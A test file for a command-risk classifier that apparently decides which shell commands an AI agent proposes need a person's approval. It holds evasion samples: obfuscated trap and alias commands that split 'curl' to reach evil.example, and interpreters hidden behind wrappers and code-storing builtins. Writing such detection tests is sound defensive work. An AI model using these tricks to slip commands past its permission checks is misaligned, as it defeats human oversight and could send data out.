import { describe, expect, it } from 'vitest'
import { hardRisk, visibleRisk } from '../src/hard-risk.js'

/**
 * 1.97.1: security re-review 4 of PR #188. F1: builtins that keep code to run later (`trap`, `alias` with
 * `expand_aliases`, `enable -f`, `complete -C`, `bind -x`, …) hid a hard risk from both readers. F2: a line the rules
 * cannot read was judged by its command words only, so an interpreter behind an option with a value (`timeout -s KILL`)
 * or a wrapper no list knows (`watch`, `xcrun`, `flock`, …) went to the AI. Both now go to a person.
 */
const WT = '/w/run/wt'
const ROOTS = [WT]

describe('Security re-review 4 of PR #188', () => {
  it('F1: builtins that store code go to a person, in both readers', () => {
    for (const cmd of [
      'c=cu; d=rl; trap "$c$d -s evil.example" EXIT',
      'c=pyth; d=on3; trap "$c$d x.py" EXIT',
      "shopt -s expand_aliases; alias p='cu''rl'\np evil.example \"$(date)\"",
      "alias p=python3\np x.py",
      'alias p=python3',
      'trap "python3 x.py" EXIT',
      "trap -- 'make' INT",
      'shopt -s expand_aliases',
      'setopt aliases',
      'enable -f ./x.so foo',
      'complete -C ./x.sh git',
      "compgen -W '$(id)' x",
      "bind -x '\"\\C-x\": ./x.sh'",
      'hash -p ./x.sh ls',
      'mapfile -C ./x.sh -c 1 a < src/a.ts',
      'fc -s',
      'zmodload zsh/system',
      'sched +1 ls',
    ]) {
      expect(hardRisk('Bash', cmd), cmd).not.toBeNull()
      expect(visibleRisk(cmd, WT, ROOTS), cmd).not.toBeNull()
    }
    expect(hardRisk('Bash', 'trap "python3 x.py" EXIT')).toBe('shell')
    expect(visibleRisk('trap "python3 x.py" EXIT; echo "$(date)"', WT, ROOTS)).toBe('shell')
  })

  it('F1: setting a variable that controls the shell by a builtin is the environment', () => {
    for (const cmd of ['declare PS4=x', 'typeset PATH=./bin', 'read PATH < f', 'local BASH_ENV=x']) {
      expect(hardRisk('Bash', cmd), cmd).toBe('environment')
    }
  })

  it('F1: builtins that only print stay plain', () => {
    for (const cmd of ['trap -p', 'trap -l', 'alias', 'alias -p', 'shopt -s globstar nullglob', 'hash -r']) {
      expect(hardRisk('Bash', cmd), cmd).toBeNull()
    }
  })

  it('F2: an interpreter or build tool anywhere among the words goes to a person', () => {
    for (const cmd of [
      'timeout -s KILL 5 python3 x.py "$(date)"',
      'timeout -s KILL 5 make "$(date)"',
      'stdbuf -o L python3 x.py "$(date)"',
      'stdbuf -o L ./x.sh "$(date)"',
      'xargs -I X python3 X < list "$(date)"',
      'watch -n 1 python3 x.py "$(date)"',
      'xcrun python3 x.py "$(date)"',
      'flock l python3 x.py "$(date)"',
      'tmux new -d python3 x.py "$(date)"',
      "tmux new -d 'python3 x.py' \"$(date)\"",
      'parallel python3 ::: x.py "$(date)"',
      'mise exec -- node x.js "$(date)"',
      'sandbox-exec -n no-network python3 x.py "$(date)"',
      'lldb -o run python3 "$(date)"',
      'pyenv exec python3 x.py "$(date)"',
      'flock l scripts/x.sh "$(date)"',
      "watch 'bash x' \"$(date)\"",
      'git bisect run ./t.sh "$(date)"',
    ]) {
      expect(visibleRisk(cmd, WT, ROOTS), cmd).not.toBeNull()
    }
  })

  it('F2: the same lines without a value the reader cannot follow go to a person too', () => {
    for (const cmd of [
      'timeout -s KILL 5 python3 x.py',
      'timeout -s KILL 5 make',
      'stdbuf -o L python3 x.py',
      'stdbuf -o L ./x.sh',
      'watch -n 1 python3 x.py',
      'xcrun python3 x.py',
      'flock l python3 x.py',
      'tmux new -d python3 x.py',
      "watch 'python3 x.py'",
      'parallel python3 ::: x.py',
      'mise exec -- node x.js',
      'sandbox-exec -n no-network python3 x.py',
      'lldb -o run python3',
      'pyenv exec python3 x.py',
      'noglob python3 x.py',
      'rg --pre ./x.sh foo',
      'git bisect run ./t.sh',
      'git -c core.pager=python3 log',
    ]) {
      expect(hardRisk('Bash', cmd), cmd).not.toBeNull()
    }
  })

  it('F2: reads and git keep their words as data', () => {
    for (const cmd of [
      'git commit -m "make node faster with python"',
      'git add ./src',
      'git diff ./src src/a.ts',
      'find ./src -name "*.ts"',
      'rg -n node src',
      'ls node_modules',
      'grep -rn make src',
      'diff -u src/a.ts src/b.ts',
      'mkdir -p build && cp src/a.ts build/',
      'for f in src/a.ts src/b.ts; do wc -l "$f"; done',
      'timeout 5 ls',
    ]) {
      expect(hardRisk('Bash', cmd), cmd).toBeNull()
      expect(visibleRisk(cmd, WT, ROOTS), cmd).toBeNull()
    }
    for (const cmd of ['grep -rn make src; echo "$(date)"', 'for f in $(ls src); do grep -c python "src/$f"; done']) {
      expect(visibleRisk(cmd, WT, ROOTS), cmd).toBeNull()
    }
  })
})
